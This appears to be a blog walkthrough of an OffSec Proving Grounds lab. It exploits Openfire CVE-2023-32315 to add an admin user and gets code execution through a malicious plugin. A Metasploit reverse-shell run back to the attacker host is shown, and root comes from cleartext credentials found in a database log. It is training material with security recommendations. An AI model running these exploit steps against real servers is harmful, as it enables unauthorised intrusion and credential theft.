---
layout: post
title: "Offsec Proving Grounds - Fired Walkthrough"
subtitle: "Medium Difficulty"
date: 2025-12-30
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, openfire, cve-2023-32315, path-traversal, rce, privilege-escalation, linux, polkit]
img: ":2025-12-30-fired/Pasted-image-20251230161736.png"
image_viewer_on: true
image_lazy_loader_on: true
---

## Overview

**Challenge/Lab:** Offsec Proving Grounds - Fired  
**Platform:** OffSec Labs  
**Difficulty:** Medium  
**Status:** ✅ Complete

### Summary

In this walkthrough, we exploit an Openfire server vulnerable to CVE-2023-32315, an authentication bypass vulnerability that allows unauthenticated users to access the admin console and achieve remote code execution. After gaining initial access, we escalate privileges by extracting cleartext credentials from the embedded database logs.

**OS:** Linux (Ubuntu)

**Flags:**
- local.txt: `750...853`
- proof.txt: (obtained via root access)

---

## Reconnaissance & Enumeration

### Initial Scan

We begin with a full port scan using `nmap`:

```bash
nmap -sC -sV -oN full_port_scan.txt -Pn 192.168.70.143 -p-
```

**Results:**

```
PORT     STATE SERVICE             VERSION
22/tcp   open  ssh                 OpenSSH 8.2p1 Ubuntu 4ubuntu0.11 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 bf:82:b5:3f:c8:cb:08:46:31:e0:6f:cc:0e:84:58:a2 (RSA)
|   256 c3:5c:62:e6:1d:38:d9:1c:7f:3f:2c:4f:99:72:14:03 (ECDSA)
|_  256 d3:45:77:f1:3e:e8:d8:30:66:29:1a:5b:7d:8b:0c:62 (ED25519)
9090/tcp open  zeus-admin?
9091/tcp open  ssl/xmltec-xmlmail?
```

**Findings:**
- Port 22 (SSH) - OpenSSH 8.2p1 Ubuntu
- Port 9090 (HTTP) - Openfire Admin Console
- Port 9091 (HTTPS) - Openfire Admin Console (SSL)

### Web Service Enumeration

Visiting `http://192.168.70.143:9090`, we discover an Openfire instance:

![:openfire-home](:2025-12-30-fired/Pasted-image-20251230161736.png)

Openfire is an XMPP (Jabber) server written in Java. The admin console is accessible on port 9090.

![:openfire-version](:2025-12-30-fired/Pasted-image-20251230161739.png)

**Version identified:** Openfire 4.7.3

---

## Vulnerability Analysis

### Vulnerability Research

Searching for Openfire vulnerabilities, we discover **CVE-2023-32315**:

![:cve-research](:2025-12-30-fired/Pasted-image-20251230161814.png)

**CVE-2023-32315 Description:**

> Openfire's administrative console, a web-based application, was found to be vulnerable to a path traversal attack via the setup environment. This permitted an unauthenticated user to use the unauthenticated Openfire Setup Environment in an already configured Openfire environment to access restricted pages in the Openfire Admin Console reserved for administrative users.

### Vulnerability Identified

**Type:** Path Traversal + Authentication Bypass (CVE-2023-32315)  
**Severity:** Critical  
**Affected Versions:** Openfire < 4.7.5

The vulnerability allows unauthenticated attackers to bypass authentication and create admin users, leading to full system compromise.

---

## Exploitation

### Tools Used

| Tool | Purpose |
|------|---------|
| nmap | Port scanning |
| CVE-2023-32315 exploit | Automated exploitation |
| Openfire plugin | Remote code execution |
| Metasploit | Alternative exploitation method |

### Method 1: Manual Exploitation

#### Step 1: Exploiting CVE-2023-32315

An exploit is available on GitHub:

**Exploit:** [https://github.com/miko550/CVE-2023-32315](https://github.com/miko550/CVE-2023-32315)

Clone the repository:

```bash
git clone https://github.com/miko550/CVE-2023-32315
cd CVE-2023-32315
pip3 install -r requirements.txt
```

![:clone-exploit](:2025-12-30-fired/Pasted-image-20251230162024.png)

Run the exploit:

```bash
python3 CVE-2023-32315.py -t http://192.168.70.143:9090
```

![:exploit-running](:2025-12-30-fired/Pasted-image-20251230162050.png)

**Output:**

```
[..] Checking target: http://192.168.70.143:9090
Successfully retrieved JSESSIONID: node01txetjm2cw3551qw17ldhriupt9.node0 + csrf: efa4RxNa4vUu3fl
User added successfully: url: http://192.168.70.143:9090 username: nf3y7f password: qiiowo
```

The exploit successfully creates a new admin user with random credentials!

#### Step 2: Logging into Admin Console

Log in to the Openfire Admin Console using the generated credentials:

![:admin-login](:2025-12-30-fired/Pasted-image-20251230162455.png)

![:admin-dashboard](:2025-12-30-fired/Pasted-image-20251230162517.png)

We now have full administrative access to the Openfire server!

#### Step 3: Achieving RCE via Plugin Upload

Openfire allows administrators to upload custom plugins, which can be leveraged for remote code execution.

Navigate to **Plugins** tab:

![:plugins-tab](:2025-12-30-fired/Pasted-image-20251230162553.png)

Upload the malicious plugin JAR file from the exploit repository:

**Plugin:** `openfire-management-tool-plugin.jar`

![:plugin-upload](:2025-12-30-fired/Pasted-image-20251230162607.png)

![:plugin-uploaded](:2025-12-30-fired/Pasted-image-20251230162609.png)

After uploading, navigate to **Server → Server Settings → Management Tool**:

![:management-tool](:2025-12-30-fired/Pasted-image-20251230162638.png)

Login to the management tool with password `123`:

![:management-login](:2025-12-30-fired/Pasted-image-20251230162954.png)

Select "System Command" from the dropdown menu:

![:system-command](:2025-12-30-fired/Pasted-image-20251230163050.png)

We now have code execution as the `openfire` user!

![:rce-confirmed](:2025-12-30-fired/Pasted-image-20251230163717.png)

```bash
~ id
uid=114(openfire) gid=118(openfire) groups=118(openfire)

~ whoami
openfire

~ cat /home/openfire/local.txt
750...853
```

### Method 2: Metasploit

Alternatively, we can use Metasploit for automated exploitation:

**Module:** `exploit/multi/http/openfire_auth_bypass_rce_cve_2023_32315`

**Reference:** [https://www.rapid7.com/db/modules/exploit/multi/http/openfire_auth_bypass_rce_cve_2023_32315/](https://www.rapid7.com/db/modules/exploit/multi/http/openfire_auth_bypass_rce_cve_2023_32315/)

```bash
msf6 exploit(multi/http/openfire_auth_bypass_rce_cve_2023_32315) > set RHOSTS 192.168.70.143
msf6 exploit(multi/http/openfire_auth_bypass_rce_cve_2023_32315) > set LHOST 192.168.70.147
msf6 exploit(multi/http/openfire_auth_bypass_rce_cve_2023_32315) > exploit
```

**Output:**

```
[*] Started reverse TCP handler on 192.168.70.147:4444 
[*] Running automatic check ("set AutoCheck false" to disable)
[+] The target appears to be vulnerable. Openfire version is 4.7.3
[*] Grabbing the cookies.
[*] JSESSIONID=node0q27qq25ls7n71g1oxvd9ekbkp12.node0
[*] csrf=j4E6VAsKIzTqp68
[*] Adding a new admin user.
[*] Logging in with admin user "vwzqdddajw" and password "CJPpCUbB61".
[*] Upload and execute plugin "jpXitp0huvuLFA" with payload "java/shell/reverse_tcp".
[*] Sending stage (2952 bytes) to 192.168.70.143
[*] Command shell session 1 opened

id
uid=114(openfire) gid=118(openfire) groups=118(openfire)
whoami
openfire
cat /home/openfire/local.txt
750...853
```

---

## Post-Exploitation

### Access Achieved

**User:** openfire → root  
**Privilege Level:** User → Root (via database credential extraction)

### Privilege Escalation

#### Enumerating the Embedded Database

After gaining access to the Openfire instance, we notice during enumeration that the Email Settings contain SMTP credentials:

![:email-settings](:2025-12-30-fired/Pasted-image-20251230172416.png)

The SMTP server is configured with username `root` and a password hash. By modifying the HTML input field from `type="password"` to `type="text"`, we can view the hash:

```
7500e014a4f590847aed85e89117a853
```

However, this hash cannot be cracked with standard wordlists.

#### Exploring the Filesystem

Openfire uses an embedded database by default. Let's enumerate the filesystem:

```bash
cd /usr/share/openfire
ls -la
```

**Output:**

```
total 24
drwxr-x---   4 openfire openfire  4096 Jun 26 12:59 .
drwxr-xr-x 130 root     root      4096 Jun 26 12:59 ..
lrwxrwxrwx   1 openfire openfire    13 Aug  2  2022 conf -> /etc/openfire
lrwxrwxrwx   1 openfire openfire    29 Aug  2  2022 embedded-db -> /var/lib/openfire/embedded-db
drwxr-x---   2 openfire openfire 12288 Jun 26 12:59 lib
lrwxrwxrwx   1 openfire openfire    17 Aug  2  2022 logs -> /var/log/openfire
lrwxrwxrwx   1 openfire openfire    25 Aug  2  2022 plugins -> /var/lib/openfire/plugins
drwxr-x---   3 openfire openfire  4096 Jun 26 12:59 resources
```

The `embedded-db` directory is symlinked to `/var/lib/openfire/embedded-db`.

![:database-location](:2025-12-30-fired/Pasted-image-20251230172639.png)

#### Extracting Cleartext Credentials

List the database files:

```bash
ls -la /var/lib/openfire/embedded-db
```

**Output:**

```
total 48
drwxr-x--- 3 openfire openfire  4096 Jun 26 13:00 .
drwxr-x--- 4 openfire openfire  4096 Jun 26 12:59 ..
-rw-r--r-- 1 openfire openfire    16 Jun 26 13:21 openfire.lck
-rw-r--r-- 1 openfire openfire 20998 Jun 26 13:16 openfire.log
-rw-r--r-- 1 openfire openfire   100 Jun 26 13:00 openfire.properties
-rw-r--r-- 1 openfire openfire  1494 Jun 26 13:00 openfire.script
drwxr-xr-x 2 openfire openfire  4096 Jun 26 13:00 openfire.tmp
```

![:database-files](:2025-12-30-fired/Pasted-image-20251230172721.png)

The `openfire.log` file was recently modified. Let's search for SMTP credentials:

```bash
cat /var/lib/openfire/embedded-db/openfire.log | grep smtp
```

![:grep-smtp](:2025-12-30-fired/Pasted-image-20251230172947.png)

**Output:**

```
INSERT INTO OFPROPERTY VALUES('mail.smtp.host','localhost',0,NULL)
DELETE FROM OFPROPERTY WHERE NAME='mail.smtp.port'
INSERT INTO OFPROPERTY VALUES('mail.smtp.port','25',0,NULL)
DELETE FROM OFPROPERTY WHERE NAME='mail.smtp.username'
INSERT INTO OFPROPERTY VALUES('mail.smtp.username','root',0,NULL)
DELETE FROM OFPROPERTY WHERE NAME='mail.smtp.password'
INSERT INTO OFPROPERTY VALUES('mail.smtp.password','OpenFireAtEveryone',0,NULL)
DELETE FROM OFPROPERTY WHERE NAME='mail.smtp.ssl'
INSERT INTO OFPROPERTY VALUES('mail.smtp.ssl','false',0,NULL)
```

**Critical finding:** The root password is stored in cleartext in the database log!

```
root:OpenFireAtEveryone
```

![:password-found](:2025-12-30-fired/Pasted-image-20251230173001.png)

#### Switching to Root

Upgrade to an interactive shell and switch to root:

```bash
python3 -c 'import pty;pty.spawn("/bin/bash");'
su root
Password: OpenFireAtEveryone
```

**Success!**

```bash
root@openfire:/usr/share/openfire# id
uid=0(root) gid=0(root) groups=0(root)
```

We now have root access!

---

## Alternative Privilege Escalation: Polkit (CVE-2021-3560)

During enumeration, we also discovered that the system is vulnerable to **Polkit CVE-2021-3560**:

![:polkit-vuln](:2025-12-30-fired/Pasted-image-20251230164021.png)

![:polkit-check](:2025-12-30-fired/Pasted-image-20251230164036.png)

![:polkit-details](:2025-12-30-fired/Pasted-image-20251230164310.png)

This vulnerability allows local privilege escalation by exploiting a race condition in polkit's D-Bus interface.

**Exploit:** [https://github.com/Almorabea/Polkit-exploit](https://github.com/Almorabea/Polkit-exploit)

![:polkit-exploit](:2025-12-30-fired/Pasted-image-20251230164838.png)

![:polkit-execution](:2025-12-30-fired/Pasted-image-20251230165135.png)

**Reference:** [HackingArticles - Linux Privilege Escalation Polkit CVE-2021-3560](https://www.hackingarticles.in/linux-privilege-escalation-polkit-cve-2021-3560/)

![:polkit-article](:2025-12-30-fired/Pasted-image-20251230165359.png)

![:polkit-steps](:2025-12-30-fired/Pasted-image-20251230165433.png)

![:polkit-success](:2025-12-30-fired/Pasted-image-20251230165437.png)

![:polkit-root](:2025-12-30-fired/Pasted-image-20251230165508.png)

This provides an alternative path to root access.

---

## Key Findings & Lessons Learned

### What Worked Well
- **Version disclosure** on the login page helped identify the exact vulnerability
- **Public exploit availability** made the authentication bypass straightforward
- **Plugin upload functionality** provided a clean path to RCE
- **Database log enumeration** revealed cleartext credentials
- **Multiple privilege escalation paths** (database credentials + Polkit CVE)

### Challenges Encountered
- **Challenge:** The SMTP password hash couldn't be cracked with standard wordlists
- **Resolution:** Searched for alternative credential sources and found cleartext passwords in database logs

- **Challenge:** Understanding the path traversal exploitation mechanism
- **Resolution:** Reviewed CVE details and exploit code to understand the setup environment bypass

### Key Takeaways
- Path traversal vulnerabilities can bypass authentication in web applications
- Admin consoles with plugin upload functionality are high-value targets
- Database logs often contain sensitive information including cleartext credentials
- Password reuse across services (SMTP → system root) is a critical security weakness
- Always enumerate application-specific directories and configuration files
- Multiple CVEs may exist on the same system, providing redundant exploitation paths

### Security Recommendations
1. **Update Software:** Keep Openfire and all services updated to patch known vulnerabilities
2. **Disable Setup Environment:** Ensure the setup environment is properly disabled after initial configuration
3. **Secure Credentials:** Never store cleartext passwords in logs or configuration files
4. **Unique Passwords:** Use different passwords for different services and accounts
5. **Log Security:** Implement log rotation and restrict access to sensitive log files
6. **Plugin Security:** Restrict plugin upload functionality to trusted administrators only
7. **Patch Management:** Regularly update system packages to address vulnerabilities like Polkit CVE-2021-3560

---

## References

- [CVE-2023-32315 - NVD](https://nvd.nist.gov/vuln/detail/CVE-2023-32315)
- [CVE-2023-32315 Exploit](https://github.com/miko550/CVE-2023-32315)
- [Rapid7 - Openfire Auth Bypass RCE](https://www.rapid7.com/db/modules/exploit/multi/http/openfire_auth_bypass_rce_cve_2023_32315/)
- [HackingArticles - Linux Privilege Escalation Polkit CVE-2021-3560](https://www.hackingarticles.in/linux-privilege-escalation-polkit-cve-2021-3560/)
- [Polkit CVE-2021-3560 Exploit](https://github.com/Almorabea/Polkit-exploit)

---

**Status:** ✅ Complete  
**Last Updated:** 2025-12-30
